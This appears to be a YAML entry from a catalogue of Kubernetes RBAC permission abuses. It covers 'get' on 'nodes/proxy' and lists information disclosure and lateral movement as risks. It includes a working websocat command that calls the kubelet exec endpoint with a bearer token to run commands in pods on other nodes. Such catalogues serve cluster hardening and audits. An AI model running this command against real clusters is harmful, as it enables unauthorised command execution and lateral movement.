---
verb: "get"
resource: "nodes/proxy"
description: "Allows to make GET requests to the kubelet API as system:masters"
abuses:
  - type: "Information Disclosure"
    description: "Access kubelet API directly through node proxy to collect sensitive node and container information"
    references:
      - "https://github.com/kubernetes/kubernetes/issues/119640"
  - type: "Lateral Movement"
    description: "Abuse the node proxy to execute commands in containers on other nodes, enabling lateral movement across the Kubernetes cluster"
    code: |
      # Execute any command on a pod, eg. whoami
      websocat --insecure \
        --header "Authorization: Bearer $TOKEN" \
        --protocol v4.channel.k8s.io \
        "wss://$NODE_IP:10250/exec/$NAMESPACE/$POD/$CONTAINER?output=1&error=1&command=whoami"
    references:
      - "https://grahamhelton.com/blog/nodes-proxy-rce"
---
